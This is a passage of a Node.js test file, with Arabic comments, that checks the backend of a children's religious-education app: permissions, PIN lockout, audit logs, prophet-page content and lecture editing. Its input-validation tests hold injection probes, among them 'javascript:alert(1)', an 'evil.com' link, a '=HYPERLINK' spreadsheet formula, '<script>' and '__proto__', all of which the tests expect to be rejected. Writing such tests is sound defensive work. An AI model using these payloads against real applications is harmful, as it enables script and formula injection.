// اختبارات الخلفية على جدول وهمي (بدون جوجل): node backend/tests/backend.test.js
// يشغّل Code.gs كما هو داخل Node مع بدائل لـ SpreadsheetApp و PropertiesService وغيرها.
const fs = require('fs'), path = require('path'), crypto = require('crypto'), assert = require('assert');
const code = fs.readFileSync(path.join(__dirname, '..', 'Code.gs'), 'utf8');
const VOICE = fs.readFileSync(path.join(__dirname, 'fixtures', 'voice.ogg'));
const signed = (buf) => Array.from(buf, (b) => (b > 127 ? b - 256 : b));

function boot() {
  const sheets = {};
  const props = { PIN_SALT: 'salt', HMAC_KEY: 'hmac', SHEET_ID: 'x', BOT_TOKEN: 'set', FOLDER_audio: 'fa', FOLDER_images: 'fi' };
  const cache = {};
  let slept = 0;
  const tg = [], saved = [], fetches = [], shared = [];
  const lock = { held: 0 };
  // ملفات درايف ليست من مجلدات المنصة (مثل الشيت نفسه أو ملف خاص لصاحب الحساب)
  const foreign = (id) => /^ext/.test(id) || id === '1rSVqAiyoQKLvlOYMCXaTYHR_7q3HSz2RHwFN2zwHjPU';
  let mid = 1000, drv = 0;
  function mkSheet(name) {
    const data = [];
    const sh = {
      getLastRow: () => data.length,
      getLastColumn: () => Math.max(0, ...data.map(r => r.length)),
      getRange: (r, c, nr, nc) => ({
        setValues: (v) => { while (data.length < r) data.push([]); v[0].forEach((x, i) => { data[r - 1][c - 1 + i] = x; }); return { setFontWeight() {} }; },
        getValues: () => [Array.from({ length: nc }, (_, i) => (data[r - 1] || [])[c - 1 + i] ?? '')],
        setValue: (x) => { data[r - 1][c - 1] = x; }
      }),
      setFrozenRows() {},
      appendRow: (row) => data.push(row.slice()),
      deleteRow: (i) => { data.splice(i - 1, 1); },
      // مثل Sheets: النص المسبوق بـ ' (حماية الصيغ في cell_) يُقرأ بدون العلامة
      getDataRange: () => ({ getValues: () => { const w = sh.getLastColumn(); const un = (v) => (typeof v === 'string' && v[0] === "'" ? v.slice(1) : v); return data.map(r => Array.from({ length: w }, (_, i) => un(r[i] ?? ''))); } }),
      _data: data
    };
    return (sheets[name] = sh);
  }
  const ss = { getSheetByName: (n) => sheets[n] || null, insertSheet: mkSheet, getId: () => 'x', getSheets: () => Object.values(sheets) };
  const driveNames = {}, trashed = [];
  const env = {
    SpreadsheetApp: { openById: () => ss, flush: () => { lock.flushed = lock.held; } },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] ?? null, setProperty: (k, v) => { props[k] = String(v); }, setProperties: (o) => { Object.keys(o).forEach(k => { props[k] = String(o[k]); }); }, deleteProperty: (k) => { delete props[k]; } }) },
    Utilities: {
      getUuid: () => crypto.randomUUID(), DigestAlgorithm: { SHA_256: 1 },
      computeDigest: (_, s) => [...crypto.createHash('sha256').update(s).digest()].map(b => (b > 127 ? b - 256 : b)),
      computeHmacSha256Signature: (s, k) => { const b = (x) => (Array.isArray(x) ? Buffer.from(Uint8Array.from(x, (v) => v & 255)) : x); return [...crypto.createHmac('sha256', b(k)).update(b(s)).digest()].map(v => (v > 127 ? v - 256 : v)); },
      // زي Apps Script: نص من غير charset بيتحول Latin-1، والحروف العربية بتبقى «?»
      Charset: { UTF_8: 'UTF-8' },
      base64EncodeWebSafe: (x, cs) => (typeof x !== 'string' ? Buffer.from(Uint8Array.from(x.map(b => b & 255))) : cs ? Buffer.from(x, 'utf8') : Buffer.from(x.replace(/[^\x00-\xff]/g, '?'), 'latin1')).toString('base64url'),
      base64DecodeWebSafe: (s) => [...Buffer.from(s, 'base64url')],
      base64Decode: (s) => [...Buffer.from(s, 'base64')].map(b => (b > 127 ? b - 256 : b)),
      base64Encode: (x) => Buffer.from(Uint8Array.from(x, (b) => b & 255)).toString('base64'),
      newBlob: (b, type, name) => ({ getDataAsString: () => Buffer.from(b).toString(), getContentType: () => type, getBytes: () => b, _b: { type, name, size: b.length } }),
      formatDate: (d, tz, fmt) => { const o = Object.fromEntries(new Intl.DateTimeFormat('en-CA', { timeZone: tz === 'GMT' ? 'UTC' : (tz || 'UTC'), year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', hourCycle: 'h23' }).formatToParts(d).map(x => [x.type, x.value])); return String(fmt || 'yyyy-MM-dd').replace('yyyy', o.year).replace('MM', o.month).replace('dd', o.day).replace('HH', o.hour); },
      sleep: (ms) => { slept += ms; }
    },
    ContentService: { createTextOutput: (t) => ({ setMimeType: () => JSON.parse(t) }), MimeType: { JSON: 1 } },
    CacheService: { getScriptCache: () => ({ get: (k) => cache[k] ?? null, put: (k, v) => { cache[k] = v; }, remove: (k) => { delete cache[k]; } }) },
    // القفل يُحاكى بحالة «محجوز»: طلب متداخل أثناء قسم حرج لا يحصل عليه (كطلب متزامن ينتظر)
    LockService: { getScriptLock: () => ({ tryLock: () => (lock.held ? false : (lock.held = 1, true)), waitLock() { if (lock.held) throw new Error('lock busy'); lock.held = 1; }, releaseLock() { lock.held = 0; lock.clean = lock.flushed; lock.flushed = 0; } }) },
    ScriptApp: { getProjectTriggers: () => [{ getHandlerFunction: () => 'pollTelegram' }], getOAuthToken: () => 't', getService: () => ({ getUrl: () => 'u' }) },
    UrlFetchApp: { fetchAll: (reqs) => reqs.map(q => { fetches.push({ url: q.url, opts: q }); return { getResponseCode: () => (/gone/.test(q.url) ? 410 : 201) }; }), fetch: (url, opts) => {
      fetches.push({ url, opts });
      if (/api\.telegram\.org\/file\//.test(url)) { const b = { type: 'application/octet-stream', name: '' }; return { getBlob: () => ({ setName(n) { b.name = n; return this; }, setContentType(t) { b.type = t; return this; }, getBytes: () => signed(VOICE), getContentType: () => b.type, _b: b }) }; }
      if (/googleapis\.com\/upload\/drive/.test(url)) return { getResponseCode: () => 200, getHeaders: () => ({ Location: 'https://upload/session' }) };
      if (/googleapis\.com\/drive\/v3\/files\//.test(url)) {
        const [, a, b] = /bytes=(\d+)-(\d+)/.exec(opts.headers.Range);
        if (Number(a) >= VOICE.length) return { getResponseCode: () => 416, getHeaders: () => ({}), getContent: () => [] };
        const part = VOICE.subarray(Number(a), Math.min(Number(b) + 1, VOICE.length));
        return { getResponseCode: () => 206, getHeaders: () => ({ 'Content-Type': 'audio/webm', 'Content-Range': 'bytes ' + a + '-' + (Number(a) + part.length - 1) + '/' + VOICE.length }), getContent: () => signed(part) };
      }
      const m = String(url).match(/api\.telegram\.org\/bot[^/]*\/(\w+)/);
      if (m) {
        const payload = JSON.parse((opts && opts.payload) || '{}');
        tg.push({ method: m[1], ...payload });
        const result = m[1] === 'getFile' ? { file_path: 'voice/f.oga' } : m[1] === 'sendMessage' ? { message_id: ++mid } : m[1] === 'getMe' ? { username: 'Serah_2026_bot' }
          : { url: 'https://relay.example.workers.dev/hook?x', pending_update_count: 0 };
        return { getContentText: () => JSON.stringify({ ok: true, result }) };
      }
      return { getContentText: () => JSON.stringify({ ok: true, result: { url: 'https://relay.example.workers.dev/hook?x', pending_update_count: 0 } }) };
    } },
    DriveApp: { getFileById: (id) => {
      const parents = [{ getId: () => (foreign(id) ? 'owner-root' : /img|^p|^I/.test(id) ? 'fi' : 'fa') }];
      return { getMimeType: () => (/^img/.test(id) ? 'image/png' : /^pdf/.test(id) ? 'application/pdf' : 'audio/webm'), setSharing() { shared.push(id); }, getName: () => driveNames[id] || '', setTrashed() { trashed.push(id); }, getParents: () => { let i = 0; return { hasNext: () => i < parents.length, next: () => parents[i++] }; } };
    }, getFolderById: () => ({ createFile: (blob) => { saved.push({ ...(blob && blob._b) }); const fid = 'drv' + (++drv); driveNames[fid] = blob && blob._b ? String(blob._b.name || '') : ''; return { getId: () => fid }; } }), Access: {}, Permission: {} }, Logger: { log() {} }, console: { error() {}, log() {} }
  };
  const g = new Function(...Object.keys(env), code + '\nreturn { append_, makeToken_, weeklyDigest, JUZ_AMMA, pushTick, vapidJwt_, vapid_, handle_, createSuperAdmin, ensureSheet_, rows_, SCHEMA, hashPin_, VERSION, onTelegram_, BTN, oggOpusToWebm_, annRemind_ };')(...Object.values(env));
  return { g, sheets, props, mkSheet, slept: () => slept, tg, saved, fetches, shared, lock, drive: env.DriveApp };
}

// بيانات بالشكل القديم (قبل أعمدة last_login_at وجدول LoginAttempts) كما في الشيت الحقيقي
function seed(t) {
  const { g, mkSheet } = t;
  const old = { ...g.SCHEMA, Users: g.SCHEMA.Users.filter(c => c !== 'last_login_at') };
  Object.keys(old).filter(n => n !== 'LoginAttempts' && n !== 'AuditLog').forEach(n => mkSheet(n).appendRow(old[n]));
  t.sheets.Classes.appendRow(['C1', 'الفصل الأول', 'T1', 'SERAH1', 'x']);
  const U = t.sheets.Users;
  U.appendRow(['T1', 'admin', 'المعلمة', 'C1', '', g.hashPin_('482615'), '', '', '', true, 'x']);
  U.appendRow(['T2', 'teacher', 'معلمة ثانية', 'C1', '', g.hashPin_('222222'), '', '', '', true, 'x']);
  U.appendRow(['S1', 'student', 'يوسف', 'C1', '🌟', g.hashPin_('1111'), '', '', '', true, 'x']);
  U.appendRow(['S2', 'student', 'مريم', 'C1', '🌙', g.hashPin_('2222'), '', '', '', true, 'x']);
  t.sheets.Lectures.appendRow(['L1', 'C1', 'قصة نوح', '2026-11-01', 'f1', 60, 'draft', '', 'T1', 'x']);
  t.props.NEW_SUPER_PIN = '٩٨٧٦٥٤';
  g.createSuperAdmin();
}

const tests = [];
const test = (name, fn) => tests.push([name, fn]);
function setup() { const t = boot(); seed(t); const call = (a, p, tok) => t.g.handle_(a, p || {}, tok); return { ...t, call,
  login: (p) => { const r = call('login', p); assert.ok(r.ok, JSON.stringify(r)); return r.data.token; } }; }

test('الترحيل التلقائي: أعمدة وجداول جديدة بدون لمس البيانات', () => {
  const t = setup();
  t.call('ping');
  assert.ok(t.sheets.LoginAttempts, 'LoginAttempts created');
  assert.ok(t.sheets.Users._data[0].includes('last_login_at'));
  assert.strictEqual(t.g.rows_('Users').find(u => u.user_id === 'S1').name, 'يوسف');
  assert.strictEqual(t.props.SCHEMA_VERSION, String(t.g.VERSION));
});

test('ping يرجع النسخة', () => { const t = setup(); const r = t.call('ping'); assert.ok(r.ok && r.data.version === t.g.VERSION); });

test('إجراء غير معروف يُرفض', () => { const t = setup(); assert.strictEqual(t.call('dropTables').error, 'إجراء غير معروف'); });

test('الدخول يسجّل last_login_at', () => {
  const t = setup(); t.login({ user_id: 'S1', pin: '1111' });
  assert.ok(t.g.rows_('Users').find(u => u.user_id === 'S1').last_login_at);
});

test('مصفوفة الصلاحيات: كل دور يصل لما يخصه فقط', () => {
  const t = setup();
  const tok = { student: t.login({ user_id: 'S1', pin: '1111' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }),
    admin: t.login({ name: 'المعلمة', pin: '482615' }), superadmin: t.login({ name: 'م.احمد', pin: '987654' }) };
  const allowed = {
    lectures: ['student', 'teacher', 'admin', 'superadmin'],
    students: ['teacher', 'admin', 'superadmin'],
    dashboard: ['teacher', 'admin', 'superadmin'],
    auditLog: ['admin', 'superadmin'],
    users: ['superadmin'], classes: ['admin', 'superadmin'], systemHealth: ['superadmin']
  };
  for (const [action, roles] of Object.entries(allowed)) for (const role of Object.keys(tok)) {
    const r = t.call(action, {}, tok[role]);
    assert.strictEqual(r.ok, roles.includes(role), `${action} as ${role}: ${JSON.stringify(r).slice(0, 120)}`);
  }
  // النشر (الاعتماد الشرعي) للأدمن فقط
  assert.ok(!t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, tok.teacher).ok);
  assert.ok(t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, tok.admin).ok);
  assert.ok(!t.call('students', {}).ok, 'no token');
  assert.ok(!t.call('students', {}, tok.student + 'x').ok, 'tampered token');
});

test('كل إجراء له سياسة صلاحيات (لا يوجد إجراء مكشوف بالخطأ)', () => {
  const t = setup();
  const unknown = ['__proto__', 'constructor', 'toString'].map(a => t.call(a));
  unknown.forEach(r => assert.strictEqual(r.ok, false));
});

test('منع التخمين: 5 أخطاء تقفل 10 دقائق، والقفل يمنع حتى الرمز الصحيح', () => {
  const t = setup();
  for (let i = 1; i <= 4; i++) assert.strictEqual(t.call('login', { user_id: 'S1', pin: '0000' }).error, 'الرمز غير صحيح');
  assert.match(t.call('login', { user_id: 'S1', pin: '0000' }).error, /انتظر 10 دقيقة/);
  assert.match(t.call('login', { user_id: 'S1', pin: '1111' }).error, /محاولات كثيرة خاطئة/);
  // طفل آخر غير متأثر
  assert.ok(t.call('login', { user_id: 'S2', pin: '2222' }).ok);
  // بعد انتهاء القفل: الدخول الصحيح يمسح العداد
  const row = t.sheets.LoginAttempts._data.findIndex(r => r[0] === 'login:S1');
  t.sheets.LoginAttempts._data[row][3] = new Date(Date.now() - 1000).toISOString();
  assert.ok(t.call('login', { user_id: 'S1', pin: '1111' }).ok);
  assert.strictEqual(Number(t.g.rows_('LoginAttempts').find(r => r.key === 'login:S1').fails), 0);
});

test('منع التخمين: من 10 أخطاء القفل 30 دقيقة', () => {
  const t = setup();
  for (let i = 0; i < 9; i++) { t.call('login', { name: 'المعلمة', pin: '000000' });
    const r = t.sheets.LoginAttempts._data.find(x => x[0] === 'login:المعلمه'); if (r) r[3] = ''; }
  assert.match(t.call('login', { name: 'المعلمة', pin: '000000' }).error, /انتظر 30 دقيقة/);
});

test('كود الفصل الخاطئ: إبطاء بعد 20 خطأ بدل القفل', () => {
  const t = setup();
  for (let i = 0; i < 25; i++) t.call('classInfo', { code: 'WRONG' + i });
  assert.ok(t.slept() > 0);
  assert.ok(t.call('classInfo', { code: 'serah1' }).ok, 'الكود الصحيح يعمل دائمًا');
});

test('عرض كـ: يعمل للمطوّر فقط، ويرى بعين المستخدم، ويمنع الحفظ', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' });
  const admin = t.login({ name: 'المعلمة', pin: '482615' });
  assert.ok(!t.call('viewAs', { user_id: 'S1' }, admin).ok, 'admin cannot viewAs');
  const v = t.call('viewAs', { user_id: 'S1' }, sa); assert.ok(v.ok, JSON.stringify(v));
  assert.strictEqual(v.data.user.name, 'يوسف');
  const kid = v.data.token;
  assert.ok(t.call('lectures', {}, kid).ok, 'reading works');
  assert.ok(t.call('me', {}, kid).ok);
  for (const [a, p] of [['markAttendance', { lecture_id: 'L1' }], ['suggest', { text: 'x' }]])
    assert.strictEqual(t.call(a, p, kid).error, 'وضع المعاينة للعرض فقط — لا يمكن الحفظ');
  assert.strictEqual(t.g.rows_('Attendance').length, 0);
  assert.strictEqual(t.g.rows_('Points').length, 0);
  const vt = t.call('viewAs', { user_id: 'T1' }, sa).data.token;
  assert.ok(t.call('students', {}, vt).ok);
  assert.ok(!t.call('addStudent', { name: 'x', pin: '1234' }, vt).ok);
  assert.ok(!t.call('viewAs', { user_id: 'S2' }, vt).ok, 'cannot chain viewAs');
  const log = t.g.rows_('AuditLog').filter(a => a.action === 'viewAs');
  assert.strictEqual(log.length, 2);
});

test('إدارة المستخدمين للمطوّر: دور، تعطيل، رمز جديد، وحماية حسابه', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' });
  const users = t.call('users', {}, sa).data;
  assert.strictEqual(users.length, 5);
  assert.ok(users.every(u => !('pin_hash' in u)), 'no pin hashes leaked');
  assert.strictEqual(users.find(u => u.user_id === 'S1').class_name, 'الفصل الأول');
  assert.ok(t.call('setRole', { user_id: 'T2', role: 'admin' }, sa).ok);
  assert.strictEqual(t.g.rows_('Users').find(u => u.user_id === 'T2').role, 'admin');
  assert.ok(!t.call('setRole', { user_id: 'T2', role: 'superadmin' }, sa).ok, 'cannot grant superadmin');
  assert.ok(!t.call('setRole', { user_id: 'S1', role: 'teacher' }, sa).ok, 'student stays student');
  const self = users.find(u => u.role === 'superadmin').user_id;
  assert.ok(!t.call('setRole', { user_id: self, role: 'teacher' }, sa).ok, 'not self');
  assert.ok(!t.call('setUserActive', { user_id: self, active: false }, sa).ok, 'not self');
  assert.ok(t.call('setUserActive', { user_id: 'S2', active: false }, sa).ok);
  assert.ok(!t.call('login', { user_id: 'S2', pin: '2222' }).ok, 'disabled cannot login');
  assert.ok(t.call('setUserActive', { user_id: 'S2', active: true }, sa).ok);
  assert.ok(t.call('login', { user_id: 'S2', pin: '2222' }).ok, 'restored');
  assert.ok(!t.call('setUserPin', { user_id: 'T1', pin: '1234' }, sa).ok, 'teacher pin >= 6');
  assert.ok(t.call('setUserPin', { user_id: 'T1', pin: '٥٥٥٥٥٥' }, sa).ok);
  assert.ok(t.call('login', { name: 'المعلمة', pin: '555555' }).ok);
  assert.ok(!t.call('setUserPin', { user_id: 'S1', pin: '12345' }, sa).ok, 'kid pin = 4');
});

test('الرمز الجديد يفك قفل الحساب', () => {
  const t = setup();
  for (let i = 0; i < 5; i++) t.call('login', { user_id: 'S1', pin: '0000' });
  const sa = t.login({ name: 'م.احمد', pin: '987654' });
  assert.ok(t.call('setUserPin', { user_id: 'S1', pin: '3333' }, sa).ok);
  assert.ok(t.call('login', { user_id: 'S1', pin: '3333' }).ok);
});

test('سجل العمليات: الكتابات الإدارية تُسجَّل بدون رموز سرية', () => {
  const t = setup();
  const admin = t.login({ name: 'المعلمة', pin: '482615' });
  t.call('addStudent', { name: 'علي', pin: '4444' }, admin);
  t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, admin);
  const log = t.call('auditLog', {}, admin).data;
  const add = log.find(a => a.action === 'addStudent');
  assert.ok(add && add.name === 'المعلمة');
  assert.ok(!add.details_json.includes('4444'), 'pin not logged');
  assert.ok(log.find(a => a.action === 'setLectureStatus' && a.target_id === 'L1'));
});

test('صحة النظام', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' });
  const h = t.call('systemHealth', {}, sa).data;
  assert.strictEqual(h.version, t.g.VERSION);
  assert.ok(h.tables.find(x => x.name === 'Users').rows === 5);
  assert.ok(h.settings.find(s => s.key === 'BOT_TOKEN').set);
  assert.ok(!JSON.stringify(h).includes('hmac'), 'no secret values');
  assert.strictEqual(h.bot.webhook, 'https://relay.example.workers.dev/…');
  assert.deepStrictEqual(h.triggers, ['pollTelegram']);
});

test('المطوّر يعمل على الفصل الأول تلقائيًا أو الفصل المطلوب', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' });
  assert.deepStrictEqual(t.call('students', {}, sa).data.map(s => s.name).sort(), ['مريم', 'يوسف']);
  assert.strictEqual(t.call('students', { class_id: 'C9' }, sa).error, 'الفصل غير موجود');
  const c = t.call('classes', {}, sa).data[0];
  assert.deepStrictEqual([c.kids, c.lectures, c.teacher], [2, 1, 'المعلمة']);
});

let failed = 0;
// ===== رحلة الأنبياء (المرحلة 3) =====
const SEED = [
  { prophet_id: 'adam', name: 'آدم', title: 'سيدنا آدم عليه السلام', tag: 'المحطة ١', text: 'أول البشر', symbol: '' },
  { prophet_id: 'noah', name: 'نوح', title: 'سيدنا نوح عليه السلام', tag: 'المحطة ٣', text: 'صبر سنين', symbol: 'ark', symbol_name: 'السفينة' },
  { prophet_id: 'yusuf', name: 'يوسف', title: 'سيدنا يوسف عليه السلام', tag: 'المحطة ١١', text: 'صبر', symbol: 'yusuf_dream' }
];
function journeySetup() {
  const t = setup();
  const tok = { student: t.login({ user_id: 'S1', pin: '1111' }), teacher: t.login({ name: 'معلمة ثانية', pin: '222222' }),
    admin: t.login({ name: 'المعلمة', pin: '482615' }), superadmin: t.login({ name: 'م.احمد', pin: '987654' }) };
  return { t, tok };
}

test('الرحلة: الجدول الفاضي يرجع [] (الموقع يستخدم الاحتياطي)، والاستيراد مرة واحدة للأدمن فقط', () => {
  const { t, tok } = journeySetup();
  const j = t.call('journey', {}, tok.student);
  assert.ok(j.ok); assert.deepStrictEqual(j.data, []);
  assert.ok(!t.call('seedProphets', { list: SEED }, tok.teacher).ok, 'teacher cannot seed');
  const r = t.call('seedProphets', { list: SEED }, tok.admin);
  assert.ok(r.ok && r.data === 3, JSON.stringify(r));
  assert.strictEqual(t.call('seedProphets', { list: SEED }, tok.admin).error, 'الأقسام موجودة بالفعل');
  const list = t.call('journey', {}, tok.student).data;
  assert.deepStrictEqual(list.map(p => p.prophet_id), ['adam', 'noah', 'yusuf']);
  assert.strictEqual(list[1].symbol, 'ark');
  assert.strictEqual(list[2].symbol, 'yusuf_dream');
});

test('الرحلة: إخفاء وترتيب وتعديل وإضافة وحذف قسم', () => {
  const { t, tok } = journeySetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  assert.ok(t.call('saveProphet', { prophet_id: 'noah', name: 'نوح', title: 'سيدنا نوح', text: 'نص جديد', symbol: 'rocket', visible: false }, tok.admin).ok);
  let list = t.call('journey', {}, tok.student).data;
  assert.deepStrictEqual(list.map(p => p.prophet_id), ['adam', 'yusuf'], 'hidden prophet not shown');
  const all = t.call('journeyAdmin', {}, tok.admin).data;
  const noah = all.find(p => p.prophet_id === 'noah');
  assert.strictEqual(noah.visible, false); assert.strictEqual(noah.text, 'نص جديد'); assert.strictEqual(noah.symbol, '', 'unknown symbol dropped');
  assert.ok(t.call('reorderProphets', { ids: ['yusuf', 'adam', 'noah'] }, tok.admin).ok);
  assert.deepStrictEqual(t.call('journey', {}, tok.student).data.map(p => p.prophet_id), ['yusuf', 'adam']);
  const add = t.call('saveProphet', { name: 'هود', new_id: 'hud', title: 'سيدنا هود عليه السلام' }, tok.admin);
  assert.ok(add.ok && add.data === 'hud');
  assert.strictEqual(t.call('journey', {}, tok.student).data.at(-1).prophet_id, 'hud');
  assert.ok(!t.call('saveProphet', { name: '' }, tok.admin).ok, 'name required');
  t.call('saveContent', { prophet_id: 'hud', kind: 'text', body: 'نص' }, tok.admin);
  assert.ok(t.call('deleteProphet', { prophet_id: 'hud' }, tok.admin).ok);
  assert.ok(!t.call('journeyAdmin', {}, tok.admin).data.some(p => p.prophet_id === 'hud'));
  assert.ok(!t.g.rows_('ProphetContent').some(c => c.prophet_id === 'hud'), 'content removed with prophet');
  assert.ok(!t.call('saveProphet', { prophet_id: 'adam', name: 'x' }, tok.teacher).ok, 'teacher cannot edit');
});

test('أمن: رموز الأنبياء الجديدة مقبولة، وأي قيمة خارج القائمة (أو حقن) تُسقط', () => {
  const { t, tok } = journeySetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  const sym = (symbol) => { t.call('saveProphet', { prophet_id: 'adam', name: 'آدم', symbol }, tok.admin);
    return t.call('journeyAdmin', {}, tok.admin).data.find(p => p.prophet_id === 'adam').symbol; };
  assert.strictEqual(sym('camel'), 'camel');
  assert.strictEqual(sym('planets11_sun_moon'), 'planets11_sun_moon');
  for (const bad of ['__proto__', 'constructor', 'toString', '=HYPERLINK("x")', 'camel ', 'CAMEL', { toString: () => 'x' }])
    assert.strictEqual(sym(bad), '', 'rejected: ' + String(bad));
  assert.ok(!t.call('saveProphet', { prophet_id: 'adam', name: 'آدم', symbol: 'camel' }, tok.teacher).ok, 'teacher cannot set symbol');
});

test('صفحة النبي: العناصر الجديدة تنتظر الاعتماد، والطفل يرى المعتمد الظاهر فقط', () => {
  const { t, tok } = journeySetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  const a = t.call('saveContent', { prophet_id: 'noah', kind: 'text', title: 'القصة', body: 'بنى السفينة' }, tok.admin).data;
  const b = t.call('saveContent', { prophet_id: 'noah', kind: 'youtube', title: 'فيديو', url: 'https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=10' }, tok.admin).data;
  const c = t.call('saveContent', { prophet_id: 'noah', kind: 'image', file_id: 'img1' }, tok.admin).data;
  assert.deepStrictEqual(t.call('prophet', { id: 'noah' }, tok.student).data.items, [], 'nothing approved yet');
  assert.strictEqual(t.call('prophet', { id: 'noah', preview: true }, tok.admin).data.items.length, 3, 'admin preview sees all');
  assert.strictEqual(t.call('prophet', { id: 'noah', preview: true }, tok.student).data.items.length, 0, 'student cannot preview');
  [a, b, c].forEach(id => assert.ok(t.call('setContentFlags', { item_id: id, approved: true }, tok.admin).ok));
  t.call('setContentFlags', { item_id: c, visible: false }, tok.admin);
  const items = t.call('prophet', { id: 'noah' }, tok.student).data.items;
  assert.deepStrictEqual(items.map(i => i.kind), ['text', 'youtube']);
  assert.strictEqual(items[1].url, 'dQw4w9WgXcQ', 'stored as video id');
  assert.ok(t.call('reorderContent', { ids: [b, a, c] }, tok.admin).ok);
  assert.deepStrictEqual(t.call('prophet', { id: 'noah' }, tok.student).data.items.map(i => i.item_id), [b, a]);
  assert.ok(t.call('deleteContent', { item_id: a }, tok.admin).ok);
  assert.deepStrictEqual(t.call('prophet', { id: 'noah' }, tok.student).data.items.map(i => i.item_id), [b]);
  assert.ok(!t.call('saveContent', { prophet_id: 'noah', kind: 'text', body: 'x' }, tok.teacher).ok, 'teacher cannot add');
});

test('روابط يوتيوب: كل الأشكال المعروفة، ورفض غيرها', () => {
  const { t, tok } = journeySetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  const ok = ['https://youtu.be/dQw4w9WgXcQ', 'https://www.youtube.com/shorts/dQw4w9WgXcQ', 'https://m.youtube.com/watch?feature=x&v=dQw4w9WgXcQ',
    'https://www.youtube.com/embed/dQw4w9WgXcQ', 'dQw4w9WgXcQ', 'https://youtube.com/live/dQw4w9WgXcQ?si=1'];
  for (const url of ok) {
    const r = t.call('saveContent', { prophet_id: 'adam', kind: 'youtube', url }, tok.admin);
    assert.ok(r.ok, url + ' ' + JSON.stringify(r));
  }
  for (const url of ['https://vimeo.com/123', 'javascript:alert(1)', 'https://evil.com/watch?v=dQw4w9WgXcQ', '', 'https://youtube.com/watch?v=short']) {
    assert.strictEqual(t.call('saveContent', { prophet_id: 'adam', kind: 'youtube', url }, tok.admin).error, 'رابط يوتيوب غير صحيح', url);
  }
  assert.ok(t.g.rows_('ProphetContent').every(c => c.url === 'dQw4w9WgXcQ'));
  assert.strictEqual(t.call('saveContent', { prophet_id: 'adam', kind: 'html', body: '<script>' }, tok.admin).error, 'نوع غير صحيح');
  assert.strictEqual(t.call('saveContent', { prophet_id: 'adam', kind: 'audio' }, tok.admin).error, 'ارفع الملف أولًا');
  assert.strictEqual(t.call('saveContent', { prophet_id: 'none', kind: 'text', body: 'x' }, tok.admin).error, 'القسم غير موجود');
});

test('الرحلة في وضع «عرض كـ»: القراءة مسموحة والكتابة مرفوضة', () => {
  const { t, tok } = journeySetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  const imp = t.call('viewAs', { user_id: 'T1' }, tok.superadmin).data.token;
  assert.ok(t.call('journeyAdmin', {}, imp).ok);
  assert.strictEqual(t.call('saveProphet', { prophet_id: 'adam', name: 'x' }, imp).error, 'وضع المعاينة للعرض فقط — لا يمكن الحفظ');
});

// ===== المرحلة 4: المحاضرات والبوت بالأزرار =====
function botSetup() {
  const { t, tok } = journeySetup();
  t.call('ping'); // الترحيل: جداول وأعمدة جديدة
  let uid = 1;
  const send = (chat, msg) => t.g.onTelegram_({ update_id: uid++, message: Object.assign({ message_id: 500 + uid, chat: { id: chat, type: 'private' } }, typeof msg === 'string' ? { text: msg } : msg) });
  const last = (chat) => [...t.tg].reverse().find(x => x.method === 'sendMessage' && String(x.chat_id) === String(chat));
  const buttons = (chat) => (last(chat).reply_markup.keyboard || []).flat().map(b => b.text);
  return { t, tok, send, last, buttons, B: t.g.BTN };
}

test('المحاضرات: تعديل العنوان والتاريخ والنبي، وحذف المسودة، والمنشورة للأدمن فقط', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.ok(t.call('updateLecture', { lecture_id: 'L1', title: 'قصة سيدنا نوح', date: '2026-11-02', prophet_id: 'noah' }, tok.teacher).ok);
  const l = t.call('lectures', {}, tok.teacher).data.find(x => x.lecture_id === 'L1');
  assert.strictEqual(l.title, 'قصة سيدنا نوح'); assert.strictEqual(l.prophet_id, 'noah'); assert.strictEqual(l.date, '2026-11-02');
  assert.strictEqual(t.call('updateLecture', { lecture_id: 'L1', title: '  ' }, tok.teacher).error, 'اكتبي عنوان المحاضرة');
  assert.strictEqual(t.call('updateLecture', { lecture_id: 'L1', date: 'غدًا' }, tok.teacher).error, 'تاريخ غير صحيح');
  assert.ok(!t.call('updateLecture', { lecture_id: 'L1', title: 'x' }, tok.student).ok, 'student cannot edit');
  t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, tok.admin);
  assert.strictEqual(t.call('deleteLecture', { lecture_id: 'L1' }, tok.teacher).error, 'المحاضرة المنشورة تحذفها الأدمن فقط');
  assert.ok(t.call('deleteLecture', { lecture_id: 'L1' }, tok.admin).ok);
  assert.strictEqual(t.call('lectures', {}, tok.admin).data.length, 0);
});

test('صور المحاضرة: إضافة وترتيب وحذف، ولا تلمس محاضرات فصل آخر', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const a = t.call('addLectureImage', { lecture_id: 'L1', file_id: 'f-a' }, tok.teacher).data;
  const b = t.call('addLectureImage', { lecture_id: 'L1', file_id: 'f-b' }, tok.teacher).data;
  let l = t.call('lectures', {}, tok.teacher).data[0];
  assert.deepStrictEqual(l.images, ['f-a', 'f-b']);
  assert.deepStrictEqual(l.imageItems.map(i => i.image_id), [a, b]);
  assert.ok(!t.call('lectures', {}, tok.student).data.length || !('imageItems' in t.call('lectures', {}, tok.student).data[0]), 'kids get no ids');
  assert.ok(t.call('reorderLectureImages', { lecture_id: 'L1', ids: [b, a] }, tok.teacher).ok);
  assert.deepStrictEqual(t.call('lectures', {}, tok.teacher).data[0].images, ['f-b', 'f-a']);
  assert.strictEqual(t.call('reorderLectureImages', { lecture_id: 'L1', ids: [b, 'Ixx'] }, tok.teacher).error, 'ترتيب غير صحيح');
  assert.ok(t.call('deleteLectureImage', { image_id: a }, tok.teacher).ok);
  assert.deepStrictEqual(t.call('lectures', {}, tok.teacher).data[0].images, ['f-b']);
